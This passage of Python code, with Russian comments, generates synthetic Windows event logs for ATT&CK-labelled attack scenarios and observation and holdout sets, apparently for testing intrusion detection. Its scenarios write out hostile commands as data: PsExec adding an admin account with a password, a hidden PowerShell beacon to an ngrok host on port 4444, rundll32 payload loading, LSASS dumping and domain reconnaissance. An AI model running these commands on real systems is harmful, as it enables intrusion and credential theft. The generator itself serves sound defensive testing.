        self.proc(t + 2, ws3, "C:\\Users\\smirnova\\Downloads\\PsExec64.exe",
                  "PsExec64.exe \\\\FS-01 -accepteula -s cmd.exe /c net user backup P@ssw0rd /add", sm, CMD, c)
        self.emit(t + 4, fs, "Security", 4720, SubjectUserSid="S-1-5-18", SubjectUserName="FS-01$", SubjectDomainName=DOMAIN,
                  TargetUserName="backup", TargetDomainName="FS-01", SamAccountName="backup")
        self.emit(t + 6, fs, "Security", 4732, SubjectUserSid="S-1-5-18", SubjectUserName="FS-01$", SubjectDomainName=DOMAIN,
                  MemberName="FS-01\\backup", TargetUserName="Administrators", TargetDomainName="Builtin")
        done("A-08")

        scen("A-09", "Канал управления PowerShell (T1071.001)")
        t = base + 18 * 3600
        p = self.proc(t, ws2, PS, "powershell.exe -w hidden", pe, EXPLORER, exp)
        self.dns(t + 1, ws2, p, PS, pe, "a1b2c3.ngrok.io", "3.124.142.205")
        self.net(t + 2, ws2, p, PS, pe, "3.124.142.205", 4444)
        done("A-09")

        scen("A-10", "Запуск библиотеки через rundll32 (T1218.011)")
        t = base + 19 * 3600
        self.proc(t, ws3, "C:\\Windows\\System32\\rundll32.exe",
                  "rundll32.exe C:\\Users\\Public\\payload.dll,DllRegisterServer", sm, EXPLORER, exp)
        done("A-10")

        scen("A-11", "Дамп памяти LSASS (T1003.001)")
        t = base + 20 * 3600
        self.emit(t, ws1, SYSMON, 10, SourceProcessGUID=_guid(r), SourceImage="C:\\Users\\Public\\pd64.exe",
                  TargetImage="C:\\Windows\\system32\\lsass.exe", GrantedAccess="0x1fffff",
                  CallTrace="C:\\Windows\\SYSTEM32\\dbghelp.dll+1a2b", SourceUser=iv)
        done("A-11")

        scen("A-12", "Разведка учётных записей и домена в нерабочее время (T1087, T1482)")
        t = base + 3 * 3600
        c = self.proc(t, ws1, CMD, "cmd.exe", iv, EXPLORER, exp)
        self.proc(t + 1, ws1, "C:\\Windows\\System32\\whoami.exe", "whoami.exe /all", iv, CMD, c)
        self.proc(t + 3, ws1, "C:\\Windows\\System32\\net.exe", 'net.exe group "Domain Admins" /domain', iv, CMD, c)
        self.proc(t + 5, ws1, "C:\\Windows\\System32\\nltest.exe", "nltest.exe /dclist:corp.local", iv, CMD, c)
        done("A-12")

        scen("A-13", "Перемещение с похищенными учётными данными и выполнение через WMI (T1021, T1047)")
        t = base + 2 * 3600
        self.logon(t, ws2, "sidorov", 3, "10.10.9.77", "NTLM", "KALI", proc="-")
        self.proc(t + 5, ws2, PS, "powershell.exe -nop -EncodedCommand " + _enc("Get-Process lsass"), SYSTEM_USER, WMIPRV,
                  self.sys_guid(ws2, "wmiprvse"), "C:\\Windows\\system32\\wbem\\wmiprvse.exe -secured -Embedding")
        done("A-13")

        scen("A-14", "Подмена библиотеки в каталоге приложения (T1574.002)")
        t = base + 9 * 3600
        g = self.proc(t, ws2, "C:\\Users\\petrov\\Downloads\\putty\\putty.exe",
                      '"C:\\Users\\petrov\\Downloads\\putty\\putty.exe"', pe, EXPLORER, exp)
        self.load(t + 1, ws2, g, "C:\\Users\\petrov\\Downloads\\putty\\putty.exe",
                  "C:\\Users\\petrov\\Downloads\\putty\\version.dll", signed=False)
        g2 = self.proc(t + 60, ws2, PUTTY, f'"{PUTTY}"', pe, EXPLORER, exp)
        self.load(t + 61, ws2, g2, PUTTY, "C:\\Users\\petrov\\AppData\\Local\\Temp\\version.dll", signed=False)
        done("A-14")
        return res


def _write(path: str, events: list[dict]) -> None:
    os.makedirs(os.path.dirname(path), exist_ok=True)
    events = sorted(events, key=lambda e: e["TimeCreated"])
    with open(path, "w", encoding="utf-8") as f:
        for e in events:
            f.write(json.dumps(e, ensure_ascii=False) + "\n")


def generate(out_dir: str, days: int = 10, seed: int = 2026) -> dict:
    """Создание набора данных; возвращает сведения о файлах."""
    start = datetime(2026, 9, 7, tzinfo=timezone.utc)  # понедельник
    g = Gen(seed)
    g.period(start, days)
    obs = g.out
    _write(os.path.join(out_dir, "observation.jsonl"), obs)
    h = Gen(seed + 1)
    h.period(start + timedelta(days=days + 4), 2)
    _write(os.path.join(out_dir, "holdout.jsonl"), h.out)
    a = Gen(seed + 2)
    att = a.attacks(start + timedelta(days=days + 7))
    for name, evs in att.items():
        _write(os.path.join(out_dir, "attacks", f"{name}.jsonl"), evs)
    with open(os.path.join(out_dir, "apps.json"), "w", encoding="utf-8") as f:
        json.dump(APPS, f, ensure_ascii=False, indent=1)
    return {"observation": len(obs), "holdout": len(h.out), "attacks": {k: len(v) for k, v in att.items()}}
